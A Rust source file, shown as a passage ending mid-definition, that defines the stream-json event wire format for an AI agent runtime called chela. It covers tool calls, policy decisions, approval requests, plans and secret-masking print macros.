//! chela-transport — the stream-json wire format for the Agent Runtime Interface.
//!
//! One JSON object per line, flushed per line, per design §7. Superset-compatible with
//! `claude -p --output-format stream-json` where fields overlap, so the pool's existing
//! parser degrades gracefully on chela-specific events.
//!
//! # This crate does not format tool output
//!
//! [`Event::ToolResult`] carries an already-rendered string. Rendering and truncation live
//! in `chela-context` and must stay there — it is the single absorption point for v1 token
//! discipline (approved plan, "v0 non-foreclosure requirements" §2). If you find yourself
//! reaching for a truncation constant in this file, the logic belongs one crate down.

pub mod home;
pub mod main_compat;
pub mod plan_snapshot;
#[cfg(test)]
mod scale_budget;
pub mod scrub;

/// Best-effort stderr diagnostics, with the final secret mask applied at the write.
#[macro_export]
macro_rules! feprintln {
    ($($arg:tt)*) => {{
        use ::std::io::Write as _;
        let _ = ::std::writeln!(::std::io::stderr(), "{}", $crate::scrub::final_mask(&::std::format!($($arg)*)));
    }};
}

/// chela#512: `println!` with [`scrub::final_mask`] at the write.
#[macro_export]
macro_rules! fprintln {
    ($($arg:tt)*) => {
        ::std::println!("{}", $crate::scrub::final_mask(&::std::format!($($arg)*)))
    };
}

/// chela#512: `eprint!` with [`scrub::final_mask`] at the write.
#[macro_export]
macro_rules! feprint {
    ($($arg:tt)*) => {{
        use ::std::io::Write as _;
        let _ = ::std::write!(::std::io::stderr(), "{}", $crate::scrub::final_mask(&::std::format!($($arg)*)));
    }};
}

/// chela#512: `print!` with [`scrub::final_mask`] at the write.
#[macro_export]
macro_rules! fprint {
    ($($arg:tt)*) => {
        ::std::print!("{}", $crate::scrub::final_mask(&::std::format!($($arg)*)))
    };
}
pub mod session_spool;
pub mod text;

/// chela#765: the reported build version (`<semver>+<sha>`), re-exported from chela-policy —
/// where the one build script lives — for the crates that depend on this one and not on it.
pub use chela_policy::BUILD_VERSION;

use std::fs::File;
use std::io::{self, BufWriter, Write};
use std::path::Path;
use std::sync::atomic::{AtomicBool, AtomicU8, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::{self, JoinHandle};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde::Serialize;

/// Heartbeat cadence. The bench stall detector measures chela by the same rules it
/// measured the baselines, and its threshold is 35s — so 30s leaves headroom for a
/// scheduling hiccup without tripping it (approved plan, M4/AC7).
pub const HEARTBEAT_INTERVAL: Duration = Duration::from_secs(30);

/// chela#651 P1a: `input_ack.status`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum AckStatus {
    Accepted,
    Rejected,
}

/// What the reader did with a plain `--interactive` line or an accepted framed input
/// (`input_received.disposition`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum InputDisposition {
    /// Enqueued for the REPL (an idle or queued line; a bare `/steer` when
    /// stderr is not a terminal).
    Queue,
    /// A steer queued as a prompt because it cannot enter the running turn.
    SteerAsPrompt,
    /// `STOP` / `/stop`: cancels the running turn, never enqueued.
    Stop,
    /// A `/steer` accepted into the running turn's inbox.
    Steer,
    /// A bare `/steer` refused with a note, when stderr is a terminal.
    SteerRejected,
}

/// chela#1013: where a line the REPL took came from (`input_taken.source`).
/// `wake` is reserved for chela#999 and not emitted yet.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum InputSource {
    User,
    Steer,
    Wake,
}

/// chela#1013: what the REPL did with a line it took (`input_taken.kind`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum InputKind {
    /// A line sent to the model as a prompt.
    Turn,
    /// A slash command handled by the REPL (`/retry` may still re-run a task).
    Command,
    /// A blank line.
    Skip,
    /// `/exit` / `/quit`.
    Quit,
}

/// chela#772: `goal_state.state`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum GoalStateKind {
    /// A goal is set; `goal_state.text` and `goal_state.saved` are present.
    Set,
    /// No goal is set.
    None,
}

/// chela#782: `bg_state.state`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum BgStateKind {
    /// The snapshot was read; `items`, `queued` and `omitted` are present.
    Ok,
    /// A source could not be read; no other field is present.
    Unavailable,
}

/// chela#782: what one `bg_state.items` entry is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum BgStateItemKind {
    Agent,
    Monitor,
}

/// chela#782: which executor's monitor list a monitor came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum BgStateSource {
    /// The session runtime's own executor.
    Session,
    /// The policy bridge executor of an `agent/` model.
    Bridge,
}

/// chela#782: one running background agent or monitor in `bg_state.items`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct BgStateItem {
    pub kind: BgStateItemKind,
    /// Only monitors carry a source: the same id can exist in both monitor lists.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub source: Option<BgStateSource>,
    pub id: String,
    pub label: String,
    pub age_secs: u64,
    /// Time since the last progress, absent when it does not differ from the age.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub idle_secs: Option<u64>,
    /// chela#782: a monitor's opaque `bg_stop` target; agents have none.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub target: Option<String>,
}

/// chela#782: `bg_stopped.outcome` — what a framed `bg_stop` did.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum BgStopOutcome {
    /// The stop request was taken, or this monitor was already being stopped by one.
    Stopping,
    /// The program ended, its time limit has passed, its end is being handled for another
    /// reason, or it is finished.
    AlreadyFinished,
    /// No such id, or the start time does not match a live monitor.
    NotFound,
    /// The supervisor is closed.
    Unavailable,
}

/// chela#651 P1a / chela#827 PR-A: `process_end.reason` — why a session
/// (framed, or plain `--interactive`) ended other than by a user `end`.
/// Every non-clean cause exits 10 (fail-closed) except `idle_timeout` and
/// `signal`, which end cleanly.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum EndReason {
    /// The input spool crossed 64 MiB.
    InputSpoolOverflow,
    /// 24 h with no work in a session directory.
    IdleTimeout,
    /// SIGTERM/SIGINT/SIGHUP (the running turn ends `interrupted` first).
    Signal,
    /// The input reader stopped (EOF, read error, panic).
    ReaderDead,
    /// The signal thread died.
    SignalThreadDead,
    /// The runtime could not be built after the session dir was created.
    StartupFailed,
    /// Writing to stdout failed (framed mode without a session dir).
    DeliveryFailed,
    Stopped,
    MaxWall,
    Usage,
    TaskFinished,
    TerminalWriteFailed,
    TaskError,
}

/// Failures on a strict one-shot's authoritative producer path.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DeliveryFailure {
    Write,
    Flush,
    SpinnerCleanup,
    TaskEnd,
}

pub trait FailureRecorder: Send + Sync {
    /// Called before diagnostics; implementations must not block or do I/O.
    fn record(&self, failure: DeliveryFailure);
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum CommitDecision {
    Tee,
    NoTee,
}

#[derive(Default)]
struct StrictDelivery {
    recorder: Option<Arc<dyn FailureRecorder>>,
    sealed: bool,
    /// A stdout write failed, maybe mid-line: a signal adds no terminal event after it.
    partial_line: bool,
    /// The code of a delivered `process_end`; a signal adds no second one.
    process_end_written: Option<i32>,
    /// A signal path owns the stream; later producer events are dropped.
    signal_closed: bool,
}

/// chela#1299: why a turn failed, on its `error` event. `kind` is the exit-outcome code
/// (`turn_failed`, `provider_auth`, `policy_capability_denied`, `context_exhausted`, a budget
/// or credit code), `retryable` whether re-sending unchanged may succeed. Absent on every
/// error that is not a turn failure.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ErrorClass {
    pub kind: String,
    pub retryable: bool,
}

fn no_unlisted(n: &usize) -> bool {
    *n == 0
}

/// A discovered skill's public name and source category, without file metadata.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct SkillEntry {
    pub name: String,
    pub source: String,
    /// chela#466: the first line of the description, as `/skills` shows it (redacted and cut
    /// by the caller). Omitted when empty.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub description: String,
}

/// chela#466: an agent definition the `agent` tool can start. `source` is one of the fixed
/// words `project`, `user` and `built-in`; no file path and no body.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentEntry {
    pub name: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub description: String,
    pub source: &'static str,
}

/// chela#466, chela#480: facts about the session that `process_start` reports next to its
/// counts. Every key is omitted when unset, so a `process_start` written before the runtime
/// came up (and one from an older chela) carries none of them.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct StartFacts {
    /// Agent definitions, sorted by name. Empty when the `agent` tool is not offered.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub agents: Vec<AgentEntry>,
    /// The policy engine this run resolved: `headless` or `allow-all`. The value the run
    /// uses, after the default was resolved; not the `--policy` argument.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub policy: Option<&'static str>,
    /// Whether filesystem confinement of commands is active: the same value the policy
    /// engine is given. `false` is written; only "not known" is omitted.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub confinement_active: Option<bool>,
    /// chela#465: the preset commands run under; `sandbox_default`: chela chose it for a chat.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sandbox: Option<&'static str>,
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub sandbox_default: bool,
    /// chela#480: a policy override names the rule that turns commands off, so `policy` and
    /// `confinement_active` alone do not say commands are gated. Omitted when false.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub bash_override: bool,
    /// chela#510: whether commands (`bash`) can run in this session, as the policy engine this
    /// run resolved decides it: `off` (refused), `confined` or `unconfined`. Computed where the
    /// policy is chosen, so a client does not rebuild the rule from `policy`,
    /// `confinement_active` and `bash_override`. Other layers (a hook, a tier, an approval
    /// prompt) can still refuse or ask for a call. Omitted when not known.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub bash: Option<&'static str>,
    /// chela#609: the names a signed `command` frame may carry. Empty where none is accepted.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub commands: Vec<&'static str>,
    /// Whether the framed session accepts signed `steer` frames. Omitted when false.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub steer: bool,
    /// Whether signed `steer` frames support `only_this_reply` and application receipts.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub steer_outcomes: bool,
}

/// An instruction layer's load summary, without file paths or contents.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct InstructionLayer {
    pub kind: String,
    pub loaded: bool,
    pub file_count: usize,
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub deduplicated: bool,
}

/// chela#394: the structured outcome of one tool call, carried on `tool_result`. Fixed
/// words and small integers only; never tool output.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(tag = "code", rename_all = "snake_case")]
pub enum ToolStatus {
    Ok,
    /// The command ended with this exit code.
    Exit {
        exit: i32,
    },
    Timeout,
    Interrupted,
    /// The command was ended by this signal.
    Signal {
        signal: i32,
    },
    /// A policy engine refused the call.
    Blocked,
    Error,
}

/// One path and outcome from a file replay command.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct TurnFileResult {
    pub path: String,
    pub result: String,
}

/// ARI stream events.
///
/// `#[non_exhaustive]`: additive variants must not break consumers (binding requirement
/// from the plan's "v1/v2 design inputs" §1). v1/v2 add `thinking`, `approval_request`,
/// and `message_in`; a consumer matching on this enum must carry a wildcard arm, and a
/// consumer *parsing* the wire format must tolerate an unrecognised `type` rather than
/// failing the stream.
///
/// v0 emitted seven variants; `policy_block` (M1b) and `compact` (chela#181) followed.
/// The remaining ones are named in design §7 and are absent here rather than stubbed, so
/// nothing claims support it does not have.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(tag = "type", rename_all = "snake_case")]
#[non_exhaustive]
pub enum Event {
    TurnStart {
        turn: u32,
    },
    ToolCall {
        id: String,
        name: String,
        input: String,
        /// chela#34: the `plan` step in progress when the call was emitted (`s1`, ...),
        /// set by the emitter; absent when no step was.
        #[serde(skip_serializing_if = "Option::is_none")]
        step_id: Option<String>,
    },
    ToolResult {
        id: String,
        /// Already rendered by chela-context. Not truncated here.
        output: String,
        is_error: bool,
        /// chela#394: additive; absent when nothing is known.
        #[serde(skip_serializing_if = "Option::is_none")]
        status: Option<ToolStatus>,
    },
    /// A tool call was denied by the active policy engine (design §7).
    ///
    /// Emitted alongside the `tool_result` the denial also produces: this event is for the
    /// operator/stream consumer, the `tool_result` is for the model. The two are not
    /// redundant — a consumer that only reads `tool_result` cannot tell "the tool failed"
    /// from "the policy engine refused to run it" without also parsing `output` as prose.
    PolicyBlock {
        /// Stable identifier of the engine that denied the call, e.g. `"allow-all"`,
        /// `"headless"` — `chela_policy::PolicyEngine::policy_id`. Not an intra-doc link:
        /// this crate does not depend on `chela-policy`.
        policy_id: String,
        reason: String,
    },
    /// chela#286: every tool-call policy outcome — allows AND denials — for audit trail.
    /// `PolicyBlock` is kept for backward compat (denials only).
    PolicyEvaluated {
        tool_name: String,
        /// "allow" | "deny" | "deny_terminal"
        verdict: String,
        /// The deciding engine's id (`PolicyEngine::policy_id`, e.g. "chain", "allow-all").
        policy_id: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        input_summary: Option<String>,
    },
    /// chela#286: structured override metadata when OverridePolicy converts a denial to Allow.
    PolicyOverride {
        tool_name: String,
        original_policy_id: String,
        /// "config-signed" | "human-token"
        override_source: String,
        override_reason: String,
    },
    Message {
        text: String,
    },
    /// chela#1192 K1: a redacted live preview of assistant text, emitted only under
    /// `--include-partial-messages`. Never authoritative: the full `message` follows.
    MessageDelta {
        text: String,
    },
    /// chela#386: a bounded, redacted live tail of a running `bash` call, emitted only under
    /// `--include-tool-progress` (at most one per call per second). Never authoritative: the
    /// call's `tool_result` follows and is the only complete output.
    ToolProgress {
        id: String,
        chunk: String,
    },
    /// chela#1192 K1: every `message_delta` emitted since the last `message` (or reset) is
    /// void: the provider call that produced it failed or was retried, so no `message`
    /// will carry that text. Emitted only after at least one `message_delta`.
    MessageDeltaReset {},
    Heartbeat {
        /// Unix seconds (wall-clock), renamed from `ts` to avoid collision with the
        /// envelope's `ts` field (ISO 8601 string). Semantically accurate: this IS
        /// wall-clock Unix seconds (chela#280, R1#5).
        heartbeat_unix_secs: u64,
        /// Fraction of the context window consumed, 0..=100. `None` until the provider
        /// reports usage — reporting 0 would assert a measurement not taken.
        #[serde(skip_serializing_if = "Option::is_none")]
        context_pct: Option<u8>,
    },
    TurnEnd {
        stop_reason: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        cost_usd: Option<f64>,
        /// Whether the run hit the context limit, carried separately from `stop_reason`.
        ///
        /// `TurnSummary` holds two independent facts — how the turn ended, and whether the
        /// context was exhausted — and `stop_reason` alone could carry only one of them, so
        /// `(Done, exhausted)` and `(AssistantStopped, exhausted)` both arrived as
        /// `"context_exhausted"` and the ending was lost (chela#35).
        ///
        /// Omitted when false: a flag that is absent unless true keeps the ordinary event
        /// small, and `false` versus "not reported" is not a distinction a consumer needs
        /// here — an exhausted run is the exceptional one.
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        context_exhausted: bool,
        /// chela#758: the turn's `provider_usage` sums, which `cost_usd` is priced from.
        /// Absent when the turn made no provider call.
        #[serde(skip_serializing_if = "Option::is_none")]
        usage: Option<UsageTotals>,
    },
    /// chela#758: one provider response's token usage, copied as the provider reported it.
    /// The four counts are absent (never 0) when the response carried no usage block, and
    /// `usage_missing` says so. Within a block, a count the provider left out logs as 0. A subagent's calls are in its own log, not its parent's.
    ProviderUsage {
        /// Absent for compaction's summariser, which runs outside the iteration loop.
        #[serde(skip_serializing_if = "Option::is_none")]
        iteration: Option<u32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        model: Option<String>,
        /// Not a conversation call: compaction's summariser, or an `agent/` subprocess's
        /// spend beyond its last turn (its cost tail).
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        side_call: bool,
        #[serde(skip_serializing_if = "Option::is_none")]
        input_tokens: Option<u32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        output_tokens: Option<u32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        cache_creation_input_tokens: Option<u32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        cache_read_input_tokens: Option<u32>,
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        usage_missing: bool,
    },
    Error {
        code: String,
        fatal: bool,
        message: String,
        /// chela#1299: set on turn failures only; `None` adds no key to the wire.
        #[serde(flatten)]
        class: Option<ErrorClass>,
    },
    /// chela#489: a turn is being retried after a retryable error.
    TurnRetry {
        attempt: u32,
        max: u32,
        reason: String,
        backoff_secs: f64,
    },
    /// chela#518: the operator switched the active model at runtime (`/model`).
    /// Audit trail for cost tracking — `from`/`to` are model names.
    ModelSwitch {
        from: String,
        to: String,
    },
    /// chela#51: the outcome of a `set_model` frame `id`; exactly one per frame that
    /// reaches execution. `code` is one of `switched`, `already_active`, `invalid_model`,
    /// `sign_in_required`, `restart_required`, `build_failed`. `from`/`to` appear on
    /// `switched` and `already_active` only (a failure never echoes the requested name);
    /// `provider` is the target's provider label; `provider_changed`, `in_chain` and `auth`
    /// appear on `switched` only. `pictures` reports the resulting model capability when
    /// available. Failures carry no free text.
    ModelSwitchResult {
        id: String,
        code: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        from: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        to: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        provider: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        provider_changed: Option<bool>,
        #[serde(skip_serializing_if = "Option::is_none")]
        in_chain: Option<bool>,
        #[serde(skip_serializing_if = "Option::is_none")]
        auth: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        pictures: Option<bool>,
    },
    /// chela#651 P1a: ack for an authenticated input frame — every `prompt`,
    /// `interrupt`, `end` and P1b–P1d type, and every authenticated rejection —
    /// so a reattached client knows which inputs were consumed. An accepted
    /// `attach_hello` is answered by `attach_changed` instead.
    InputAck {
        input_id: String,
        status: AckStatus,
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<session_spool::input::RejectReason>,
    },
    /// Routed a plain input line, accepted framed work (with `CHELA_INPUT_EVENTS=1`),
    /// or an accepted framed `steer` (no env flag). `input_seq` identifies the input;
    /// `waiting` counts queued work. No text is sent.
    InputReceived {
        input_seq: u64,
        disposition: InputDisposition,
        waiting: usize,
    },
    /// Taken before the task starts: a plain input line, framed work with queue
    /// receipts enabled, or leftover framed steers (`source: steer`, numbered
    /// by the first steer, no env flag).
    InputTaken {
        input_seq: u64,
        source: InputSource,
        kind: InputKind,
        waiting: usize,
    },
    /// Framed steers that became part of the running reply, in message order, by the ids of
    /// their frames (`input_ack.input_id`). Emitted before the request that first includes
    /// them; if that request cannot be sent or fails, the turn's error says so. A rolled-back retry can include the same steers
    /// again without another event. A steer with `only_this_reply: true` never gets
    /// `not_delivered` after this event; a legacy steer can still fall back to a prompt
    /// or get `not_delivered` after rollback.
    SteerApplied {
        input_ids: Vec<String>,
    },
    /// chela#772: the state after a framed `/goal` command, before its `command_reply`.
    /// `input_id` is the command frame's id, as in `steer_applied`.
    GoalState {
        input_id: String,
        state: GoalStateKind,
        /// The whole goal made safe to show (secrets masked), only when `state` is `set`.
        #[serde(skip_serializing_if = "Option::is_none")]
        text: Option<String>,
        /// Whether the session store was read and holds this goal, only when `state` is `set`.
        #[serde(skip_serializing_if = "Option::is_none")]
        saved: Option<bool>,
    },
    /// chela#782: the state of background work after a framed `bg` with empty args,
    /// before its `command_reply`. `items`, `queued` and `omitted` are present only when
    /// `state` is `ok`. Not emitted in a session with work-queue receipts, where `bg`
    /// keeps the queued path (`input_received`, `input_taken`, `command_reply`).
    BgState {
        input_id: String,
        state: BgStateKind,
        #[serde(skip_serializing_if = "Option::is_none")]
        items: Option<Vec<BgStateItem>>,
        /// Accepted background helpers not listed in `items`: waiting for a slot,
        /// starting, or just ending.
        #[serde(skip_serializing_if = "Option::is_none")]
        queued: Option<usize>,
        /// Items left out over the 50-item limit.
        #[serde(skip_serializing_if = "Option::is_none")]
        omitted: Option<usize>,
    },
    /// chela#782: the answer to a framed `bg_stop`, before its `command_reply`. `target`
    /// is the trimmed request target and `outcome` is what happened to it.
    BgStopped {
        input_id: String,
        target: String,
        outcome: BgStopOutcome,
    },
    /// chela#651 P1b: a tool call needs the human's approval (`--approval-channel`
    /// only). Answer with an `approval_answer` frame echoing `id` as `request_id`
    /// and `action_hash`.
    ApprovalRequest {
        id: String,
        tool: String,
        action: String,
        action_hash: String,
        tier: String,
        rule: String,
        reason: String,
        /// chela#1075 B21: `action` with credential shapes and known secrets masked, for the
        /// operator-visible prompt. `action` and `action_hash` stay as hashed; the human still
        /// approves them. Absent when nothing was masked, and from an older producer.
        #[serde(skip_serializing_if = "Option::is_none")]
        action_display: Option<String>,
        /// Like `action_display`, for `reason`.
        #[serde(skip_serializing_if = "Option::is_none")]
        reason_display: Option<String>,
        /// How many parts the display copies hide; set with either display field.
        #[serde(skip_serializing_if = "Option::is_none")]
        hidden_parts: Option<u32>,
        /// chela#1192 K5: what `allow_session` pre-answers. Always `"exact_action"`: the same
        /// (rule, normalised action) only. Absent from an older producer.
        session_scope: String,
    },
    /// chela#1192: pending `approval_request` `id` was withdrawn without an answer. `reason`:
    /// `interrupted`, `timeout` or `no_human`. A later answer to it is `unknown_request`.
    ApprovalCancelled {
        id: String,
        reason: String,
    },
    /// chela#651 P1c (K3): the result of a `user_shell` frame `id`. Not in the
    /// model's context unless the client sends `share {id}`. `blocked` carries
    /// the denying policy id when nothing ran (the reason is on `policy_block`).
    UserShellResult {
        id: String,
        exit_code: Option<i32>,
        output: String,
        truncated: bool,
        #[serde(skip_serializing_if = "Option::is_none")]
        blocked: Option<String>,
    },
    /// chela#651 P1c (K4): the result of a `read_file` frame `id`: the content,
    /// or `refused` naming the rule with its `reason`.
    ReadFileResult {
        id: String,
        path: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        content: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        size: Option<u64>,
        #[serde(skip_serializing_if = "Option::is_none")]
        refused: Option<String>,
        /// Why it was refused (review r1: on the result itself, not only on a
        /// `policy_block` that policy refusals alone emit).
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<String>,
    },
    /// chela#651 P1c 3b: something the client should know to explain a later
    /// outcome. `identity_record_failed`: what Edit/Write wrote to `path` could
    /// not be recorded (`errno`), so a user `read_file` of it will be refused.
    /// chela#1074: `session_store_unavailable`: the session store at `path` could not be
    /// opened, so the run is not persisted. `errno` is 0 when the failure is not an OS error.
    SessionNote {
        kind: String,
        path: String,
        errno: i32,
    },
    /// chela#65 item 6: a framed `prompt` carrying `skill` loaded that skill for the turn
    /// that follows. `name` is the validated registry name; the skill text is never sent.
    SkillLoaded {
        name: String,
    },
    /// chela#281 PR-281b: what a REPL slash command (`/orchestrate`, `/tasks`) answered, so a
    /// client that never sees the child's stderr (chela-tui) can show it. Each line is already
    /// redacted and one line long. `code` (chela#609: `/goal`, `/compact`) is the outcome.
    CommandReply {
        command: String,
        lines: Vec<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        code: Option<String>,
    },
    /// Result of replaying a turn's files; relative paths and outcomes only.
    TurnFiles {
        turn: Option<u32>,
        action: String,
        files: Vec<TurnFileResult>,
    },
    /// chela#651 P1d (K7): `propose_plan` put this plan to the human. A
    /// proposal answer must name `plan_id` AND echo `plan_hash`.
    PlanProposed {
        plan_id: String,
        plan_hash: String,
        steps: Vec<session_spool::plans::PlanStep>,
    },
    /// chela#651 P1d: how a proposal ended, exactly once per proposal:
    /// `approved`, `declined`, `timeout`, `interrupted` or `no_human`.
    PlanResolved {
        plan_id: String,
        outcome: String,
        #[serde(skip_serializing_if = "Vec::is_empty")]
        approved: Vec<String>,
        #[serde(skip_serializing_if = "Vec::is_empty")]
        skipped: Vec<String>,
    },
    /// chela#651 P1d: progress of an approved plan. Without `step_id` it ends
    /// the plan (`superseded`, `no_human`, `cancelled`) and covers every step
    /// not yet terminal: the plan state alone carries the end; step statuses
    /// do not change.
    PlanProgress {
        plan_id: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        step_id: Option<String>,
        status: String,
    },
    /// chela#34: the agent's plan as a full snapshot. `revision` only rises (a replay
    /// repeats it); `task` and `turn` say what it belongs to; every `turn_end` is preceded
    /// by a snapshot with no `pending` or `in_progress` step left. See
    /// [`plan_snapshot`] and docs/DESIGN.md.
    Plan {
        schema: u32,
        revision: u64,
        task: Option<u32>,
        turn: u32,
        steps: Vec<plan_snapshot::PlanStepWire>,
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        truncated: bool,
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        replay: bool,
    },
    /// chela#34 Design B: the model reported one step of the plan (through `plan_step`), so
    /// its status is explicit, not inferred. Follows the `plan` snapshot of the same
    /// `revision`.
    PlanStepStatus {
        schema: u32,
        revision: u64,
        task: Option<u32>,
        turn: u32,
        id: String,
        status: plan_snapshot::StepStatus,
        source: &'static str,
    },
    /// chela#651 P1a-int: an interrupt arrived while a tool that cannot be
    /// pre-empted runs; the turn ends `interrupted` when that tool returns.
    InterruptPending {
        tool: String,
    },
    /// chela#651 P1a: an attach_hello was accepted and a new epoch opened.
    AttachChanged {
        epoch: u64,
        nonce_c: String,
    },
    /// chela#651 P1a (bounded ingress): aggregated rejection of
    /// unauthenticated lines, ≤1/s with trailing flush — a flood cannot
    /// amplify into the authoritative event spool.
    InputRejected {
        count: u64,
        bytes: u64,
        since_seq: u64,
    },
    /// chela#651 P1a: `count` authenticated `attach_hello` copies with a stale
    /// `epoch_seen` (`reason: stale_hello`) since the last such event;
    /// aggregated under the same ≤1/s rule as `input_rejected`. `epoch` is the
    /// current one.
    AttachRejected {
        reason: session_spool::input::RejectReason,
        epoch: u64,
        count: u64,
    },
    /// Compaction ran on the session. Wired from `TurnObserver::on_compact` (chela#181) —
    /// previously that callback only `eprintln!`ed, so an operator watching the NDJSON
    /// stream (or its optional log-file tee) had no structured signal that a compaction
    /// happened at all.
    Compact {
        before_tokens: usize,
        after_tokens: usize,
    },
    /// chela#844 W3-2 (round 2 I2): a compaction outcome that emits no `compact`
    /// event — the under-target no-op, a STOP that interrupts the summariser, a
    /// PreCompact hook veto, or the hook infrastructure itself failing open.
    /// `code` is a stable machine string: `"compact_noop"` | `"compact_interrupted"`
    /// | `"compact_blocked"` | `"compact_hook_failed"` | `"post_compact_hook_failed"`
    /// | `"compact_veto_overridden"` | `"post_compact_context_added"`
    /// | `"compact_transcript_unavailable"` (chela#986: the transcript snapshot
    /// could not be written; the hooks got `transcript_path=""`)
    /// | `"ledger_digest_shadow"` | `"ledger_digest_shadow_failed"` (chela#43 P6-b: the
    /// ledger digest for the compaction hooks was made, or its error kind).
    /// chela-tui renders it; without it those outcomes were invisible there (the
    /// child's stderr goes to a log file shown only on exit).
    ///
    /// `"compact_noop"`/`"compact_interrupted"` are summariser-level outcomes and
    /// stay manual-trigger-only, byte-identical to base. chela#844 W3-3 re-plan
    /// (Invariant O): `"compact_blocked"`/`"compact_hook_failed"` fire for BOTH
    /// triggers — round 3 found the auto trigger with no wire signal at all for a
    /// hook block, misreported upstream as generic context exhaustion instead.
    /// `"post_compact_hook_failed"` (chela#844 W3-4 review, Critical) extends the
    /// same discipline to the symmetric advisory hook: a `PostCompact` failure is
    /// never undone, but the kernel's one chokepoint still signals it here, not
    /// only to stderr.
    ///
    /// chela#864: `"compact_veto_overridden"` — a PreCompact hook ran and said
    /// no, and `fail_mode: open` proceeded anyway (reason = the hook's own
    /// line); `"compact_hook_failed"` now means only that the hook could not
    /// run (spawn error, timeout). `"post_compact_context_added"` — PostCompact
    /// text was injected into the session (reason = `"<n> bytes"`), once per
    /// injection. Both fire for both triggers.
    CompactNotice {
        code: String,
        /// chela#844 W3-3 round 3 (review E): the human-readable cause for
        /// `"compact_blocked"`/`"compact_hook_failed"`/`"post_compact_hook_failed"` —
        /// the same capped, sanitized string the kernel prints to stderr — so a
        /// non-terminal consumer (this stream, chela-tui) sees WHY, not just that
        /// it happened. `None` for `"compact_noop"`/`"compact_interrupted"`,
        /// which have no cause to report.
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<String>,
        /// chela#844 W3-3 re-plan (Invariant O, design point 3): which trigger
        /// produced this notice — `"manual"` | `"auto"`.
        trigger: String,
    },
    /// Agent reported a phase transition (chela#311). Emitted by the `report_phase`
    /// tool or automatically when a PRP skill is invoked.
    PhaseChange {
        #[serde(skip_serializing_if = "Option::is_none")]
        from: Option<String>,
        to: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        step: Option<u32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        total: Option<u32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        label: Option<String>,
    },
    /// Emitted once per chela process, before the first task (chela#280).
    ProcessStart {
        model: String,
        /// Stable provider label for the startup model.
        #[serde(skip_serializing_if = "Option::is_none", default)]
        provider: Option<String>,
        cwd: String,
        version: String,
        interactive: bool,
        /// Whether the startup model accepts pictures.
        pictures: bool,
        skill_count: usize,
        /// Discovered skills with public, allowlisted names.
